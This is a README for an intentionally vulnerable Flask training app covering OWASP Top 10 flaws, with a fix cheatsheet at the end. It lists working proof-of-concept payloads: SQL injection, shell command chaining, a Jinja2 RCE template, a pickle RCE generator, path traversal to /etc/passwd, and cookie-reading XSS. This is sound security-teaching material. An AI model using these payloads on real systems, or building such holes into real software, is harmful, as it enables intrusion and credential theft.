# ⚡ VibeVault: OWASP Top 10 Vulnerable Web Application

**VibeVault** is a feature-rich, modern Flask + Tailwind CSS web application purpose-built for **security testing, vulnerability exploitation, patching, and documentation**.

---

## 🚀 Quick Start Guide

### 1. Requirements & Setup
Ensure Python 3 is installed along with Flask:
```bash
pip install flask
```

### 2. Initialize Database & Run Server
```bash
python3 database.py
python3 app.py
```
The application will launch locally at: **`http://127.0.0.1:5000`**

---

## 🎯 OWASP Top 10 Vulnerability Map & Exploitation Targets

### 1. SQL Injection (SQLi) — [OWASP A03: Injection]
- **Target Endpoints:**
  - `POST /login`
  - `GET /notes?search=`
- **Vulnerability Explanation:** Raw string formatting concatenates unsanitized user inputs directly into SQLite queries.
- **PoC Exploit Examples:**
  - **Auth Bypass on `/login`:**
    ```text
    Username: ' OR 1=1 --
    Password: (any password)
    ```
  - **UNION-based Data Extraction on `/notes`:**
    ```text
    http://127.0.0.1:5000/notes?search='%20UNION%20SELECT%201,'HACKED',password,0,username%20FROM%20users--
    ```

---

### 2. OS Command Injection — [OWASP A03: Injection]
- **Target Endpoint:** `POST /diagnostics`
- **Vulnerability Explanation:** Unsanitized domain/IP inputs passed directly to system shell execution commands (`subprocess.check_output(cmd, shell=True)`).
- **PoC Exploit Examples:**
  - **Arbitrary Command Chaining:**
    ```text
    Host: 127.0.0.1; id
    Host: 127.0.0.1 && cat storage/secret_system_backup.txt
    Host: 127.0.0.1 | ls -la
    ```

---

### 3. Server-Side Template Injection (SSTI) — [OWASP A03: Injection]
- **Target Endpoint:** `POST /profile` (Badge Customizer)
- **Vulnerability Explanation:** Direct template string evaluation via `render_template_string(user_input)` allowing execution within the Jinja2 rendering engine context.
- **PoC Exploit Examples:**
  - **Basic Math Evaluation:** `{{ 7 * 7 }}`
  - **Dump Flask Configuration:** `{{ config.items() }}`
  - **Remote Code Execution (RCE):**
    ```jinja2
    {{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}
    ```

---

### 4. Insecure Deserialization — [OWASP A08: Software & Data Integrity Failures]
- **Target Endpoint:** `POST /profile/import`
- **Vulnerability Explanation:** The endpoint accepts base64-encoded Python `pickle` streams and calls `pickle.loads()`, enabling arbitrary object instantiation and RCE.
- **PoC Exploit Payload Generator (Python):**
  ```python
  import pickle, base64, os

  class Exploit:
      def __reduce__(self):
          return (os.system, ("id > /tmp/hacked.txt",))

  payload = base64.b64encode(pickle.dumps(Exploit())).decode()
  print("Payload:", payload)
  ```

---

### 5. Path Traversal / Arbitrary File Read — [OWASP A01: Broken Access Control]
- **Target Endpoint:** `GET /download?file=`
- **Vulnerability Explanation:** Passes file parameters directly to `open(os.path.join(UPLOADS, filename))` without normalizing directory separators (`../`).
- **PoC Exploit Examples:**
  - **Read Confidential Vault Storage:**
    ```text
    http://127.0.0.1:5000/download?file=../storage/secret_system_backup.txt
    ```
  - **Read Application Configuration:**
    ```text
    http://127.0.0.1:5000/download?file=../config.py
    ```
  - **Read System Password File:**
    ```text
    http://127.0.0.1:5000/download?file=../../../../etc/passwd
    ```

---

### 6. Broken Access Control & IDOR — [OWASP A01: Broken Access Control]
- **Target Endpoints:**
  - `GET /user/<user_id>` (IDOR)
  - `GET /admin/users` (Unprotected Admin Interface)
  - `POST /admin/users/delete/<user_id>` (Unauthenticated Privilege Escalation)
- **Vulnerability Explanation:** Missing session authorization checks allow low-privileged or unauthenticated users to inspect user details or perform administrative actions.
- **PoC Exploit Examples:**
  - Access secret user metadata: `http://127.0.0.1:5000/user/1`
  - Access unprotected admin dashboard: `http://127.0.0.1:5000/admin/users`

---

### 7. Hardcoded Secrets & Sensitive Data Exposure — [OWASP A07: Identification & Auth Failures]
- **Target Endpoints / Source Files:**
  - Source File: `config.py`
  - Debug Endpoint: `GET /debug/config`
- **Vulnerability Explanation:** Sensitive API credentials, AWS secret keys, and JWT signing keys are stored directly in source code and exposed via debug routes.
- **PoC Verification:**
  - Visit `http://127.0.0.1:5000/debug/config` to exfiltrate hardcoded AWS keys and JWT secret keys.

---

### 8. Stored Cross-Site Scripting (XSS) — [OWASP A03: Injection]
- **Target Endpoint:** `POST /notes/create`
- **Vulnerability Explanation:** Note content is stored raw and rendered in Jinja2 using `{{ note.content | safe }}`.
- **PoC Exploit Example:**
  - Note Content: `<script>alert('XSS Executed: ' + document.cookie)</script>`

---

## 🛠️ Security Remediation Guidelines (Mending Cheatsheet)

1. **SQL Injection:** Replace raw string formatting (`f"SELECT..."`) with parameterized SQL queries (`cursor.execute("SELECT * FROM users WHERE username = ?", (username,))`).
2. **OS Command Injection:** Avoid `shell=True` and raw string formatting; use `shlex.quote()` or pass command arguments as lists (`subprocess.check_output(["ping", "-c", "1", host])`).
3. **SSTI:** Avoid `render_template_string()`; use standard parameterized Jinja2 templates (`render_template('template.html', var=val)`).
4. **Insecure Deserialization:** Replace `pickle` with safe data formats like `json` or `yaml.safe_load()`.
5. **Path Traversal:** Sanitize paths using `werkzeug.utils.secure_filename()` or verify path bounds with `os.path.abspath()` containment checks.
6. **Broken Access Control:** Implement strict decorator checks (e.g., `@login_required`, `@admin_required`) and verify session ownership (`current_user.id == target_user_id`).
7. **Hardcoded Secrets:** Move all credentials out of source code into environment variables using `python-dotenv`.
8. **Stored XSS:** Remove the `| safe` filter in templates and HTML-escape user inputs.
